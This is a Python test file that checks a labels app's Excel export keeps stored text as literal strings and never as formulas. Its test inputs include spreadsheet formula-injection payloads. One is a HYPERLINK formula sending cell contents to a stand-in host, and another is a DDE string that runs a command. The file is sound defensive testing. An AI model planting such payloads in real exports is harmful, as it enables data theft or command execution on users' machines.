"""Regression coverage for literal text in downloaded Excel workbooks."""
import datetime as dt
import io
import json
import zipfile
from xml.etree import ElementTree

import pytest
from openpyxl import load_workbook

from labels_app.db import Store
from labels_app.excel import build_workbook


@pytest.mark.parametrize("text", [
    '=HYPERLINK("https://example.invalid/?d="&A1,"click")',
    "=cmd|'/C calc'!A0",
    "+1+1",
    "-1+1",
    "@SUM(A1:A2)",
    "\t=1+1",
    "\r=1+1",
    " \t=1+1",
    "#REF!",
    "Ordinary text & <notes>",
    "O'Brien — Estates",
])
def test_export_preserves_stored_text_without_formulas(tmp_path, text):
    store = Store(str(tmp_path / "export.db"))
    store.save_settings({
        "label_printer": text,
        "sizes": [{"name": text, "w": 80, "h": 35}],
    })
    store.add_site_building("GH", text, "010", text)
    store.create_job(
        "GH", "010", "Single new",
        [(1, "GH01000001", text, False)],
        text, text, text, manual=(1, text, text),
    )
    # Include legacy stored values that current request validation may reject.
    with store.conn() as conn:
        conn.execute("UPDATE labels SET notes = ?", (text,))
        conn.execute("UPDATE settings SET value = ? WHERE key = 'base_url'", (text,))
        conn.execute("UPDATE settings SET value = ? WHERE key = 'label_printer'", (text,))
        conn.execute("UPDATE settings SET value = ? WHERE key = 'sizes'", (
            json.dumps([{"name": text, "w": 80, "h": 35}]),
        ))
        conn.execute("UPDATE sites SET name = ? WHERE code = 'GH'", (text,))
        conn.execute("UPDATE buildings SET name = ? WHERE site = 'GH'", (text,))

    data = build_workbook(store)
    wb = load_workbook(io.BytesIO(data), data_only=False)
    # The XML parser normalizes literal carriage returns on workbook reload.
    expected = text.replace("\r", "\n")
    for sheet, addresses in {
        "Settings": ["B2", "B3", "A10"],
        "Sites": ["B2", "D2"],
        "GH-010": ["C2", "D2", "E2", "J2", "K2", "L2"],
        "Print Log": ["C2", "D2", "E2"],
    }.items():
        for address in addresses:
            cell = wb[sheet][address]
            assert cell.value == expected, (sheet, address)
            assert cell.data_type == "s", (sheet, address)

    # Inspect the actual XLSX XML as well as openpyxl's round-trip interpretation.
    with zipfile.ZipFile(io.BytesIO(data)) as archive:
        for name in archive.namelist():
            if name.startswith("xl/worksheets/") and name.endswith(".xml"):
                root = ElementTree.fromstring(archive.read(name))
                assert not root.findall(
                    ".//{http://schemas.openxmlformats.org/spreadsheetml/2006/main}f"
                ), name

    assert wb["Settings"]["B4"].data_type == "n"
    assert wb["Settings"]["B10"].value == 80
    assert wb["Settings"]["C10"].value == 35
    assert isinstance(wb["Settings"]["B5"].value, dt.datetime)
    assert wb["Sites"]["C2"].value == "010"
    assert wb["Sites"]["F2"].value == 1
    assert wb["GH-010"]["B2"].value == 1
    assert wb["GH-010"]["G2"].value == 1
    assert isinstance(wb["GH-010"]["H2"].value, dt.datetime)
    assert wb["GH-010"]["H2"].number_format == "dd/mm/yyyy hh:mm"
    assert wb["Print Log"]["J2"].value == 1
    assert wb["Print Log"]["G2"].value == "010"
    assert isinstance(wb["Print Log"]["B2"].value, dt.datetime)
    assert wb["Print Log"]["B2"].number_format == "dd/mm/yyyy hh:mm"

    # Exporting never escapes or rewrites the source data.
    assert store.settings()["label_printer"] == text
    assert store.jobs()[0]["user"] == text
    assert store.building_rows("GH", "010")[0]["manual_src"] == text
